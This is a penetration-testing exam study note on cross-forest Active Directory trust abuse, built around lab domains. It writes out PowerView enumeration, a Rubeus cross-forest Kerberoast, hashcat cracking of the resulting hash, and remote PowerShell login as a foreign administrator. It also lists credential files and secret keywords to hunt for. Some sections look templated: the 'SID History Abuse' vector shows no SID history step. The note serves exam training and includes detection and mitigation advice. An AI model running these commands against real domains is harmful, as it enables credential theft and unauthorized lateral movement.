```markdown
---
tags:
  - cpts
  - penetration-testing
  - cross-forest-trust-abuse
date: "2023-11-06"
status: complete
difficulty: advanced
---

# Cross-Forest Trust Abuse

> **🎯 Objective:** Exploit bidirectional forest trust relationships to expand attack scope beyond the initial compromise domain.

---

## 📋 Overview

Cross-Forest Trust Abuse exploits bidirectional or inbound forest trust relationships to perform attacks like Kerberoasting, identify administrative privilege overlap, and abuse foreign group memberships for lateral movement across forest boundaries. This technique leverages trust authentication flows to escalate privileges and gain unauthorized access.

**Key Concepts:**
- Cross-Forest Trust Relationships
- Kerberoasting
- Foreign Group Membership Enumeration

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```powershell
# Enumerate SPNs in trusted domain
Get-DomainUser -SPN -Domain FREIGHTLOGISTICS.LOCAL | select SamAccountName
```

### Service-Specific Enumeration
```powershell
# Check group membership for privileged accounts
Get-DomainUser -Domain FREIGHTLOGISTICS.LOCAL -Identity mssqlsvc | select samaccountname,memberof

# Enumerate foreign security principals in trusted domain
Get-DomainForeignGroupMember -Domain FREIGHTLOGISTICS.LOCAL
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Bidirectional Forest Trusts | Increased attack surface across forest boundaries | High |
| Disabled SID Filtering | Unauthorized privilege escalation possible | Critical |
| Foreign Group Membership | Cross-forest administrative access | Medium |

### Misconfiguration Checklist
- [ ] Bidirectional or inbound forest trusts exist
- [ ] SID filtering disabled for external trusts
- [ ] Foreign group memberships identified

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Kerberoasting Across Forest Trusts
```powershell
# Perform Kerberoasting across forest trust
.\Rubeus.exe kerberoast /domain:FREIGHTLOGISTICS.LOCAL /user:mssqlsvc /nowrap
```

### Attack Vector 2: Foreign Group Membership Abuse
```powershell
# Enumerate foreign security principals in trusted domain
Get-DomainForeignGroupMember -Domain FREIGHTLOGISTICS.LOCAL

# Convert foreign SID to readable account name
Convert-SidToName S-1-5-21-3842939050-3880317879-2865463114-500
```

### Attack Vector 3: SID History Abuse
```powershell
# Identify cross-forest admin access
Get-DomainForeignGroupMember -Domain FREIGHTLOGISTICS.LOCAL

# Verify administrative access across forest trust
Enter-PSSession -ComputerName ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL -Credential INLANEFREIGHT\administrator
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```powershell
# Execute Kerberoasting attack across forest trust
.\Rubeus.exe kerberoast /domain:FREIGHTLOGISTICS.LOCAL /user:mssqlsvc /nowrap

# Transfer hash to Kali/Linux system for cracking
hashcat -m 13100 mssqlsvc_hash.txt /usr/share/wordlists/rockyou.txt
```

### Persistence & Lateral Movement
```powershell
# Test administrative access across forest trust
Enter-PSSession -ComputerName ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL -Credential INLANEFREIGHT\administrator

# Verify connection to target forest DC
ipconfig /all
```

---

## 🗺️ Exam Mental Model

```text
Cross-Forest Trust Abuse
  ├── Trust Discovery
  │   └── Identify bidirectional or inbound trusts
  ├── Cross-Forest Enumeration
  │   ├── SPN Discovery in Target Domain
  │   ├── Foreign Group Membership Enumeration
  │   └── SID History Abuse Identification
  ├── Attack Execution
  │   ├── Kerberoasting Across Forest Trusts
  │   ├── Foreign Group Membership Abuse
  │   └── SID History Abuse Exploitation
  └── Post-Exploitation
      ├── Privilege Escalation Paths
      └── Persistence & Lateral Movement
```

> [!SUCCESS] Cross-Forest Trust Abuse Rule of Thumb
> Always verify cross-forest administrative access and privilege overlap.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Bidirectional Forest Trusts | Monitor unusual authentication patterns | Restrict trust authentication scope |
| Disabled SID Filtering | Audit cross-forest group memberships | Enable proper SID filtering for external trusts |
| Foreign Group Membership Abuse | Detect TGS requests across trust boundaries | Isolate administrative accounts per forest |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Bidirectional or inbound forest trusts increase attack surface.
> 2. Kerberoasting can be performed across forest boundaries to obtain service account hashes.
> 3. Foreign group membership enumeration and SID history abuse are critical for cross-forest privilege escalation.

---

## 🔗 Related Topics

- [[Active Directory Enumeration]]
- [[Kerberos Attacks]]
- [[Privilege Escalation]]

---

## 🧪 Practice

- [ ] HTB Room: Academy
- [ ] CTF Challenge: Kerberoasting Across Forest Trusts
- [ ] Reproduce exploit manually without tools
```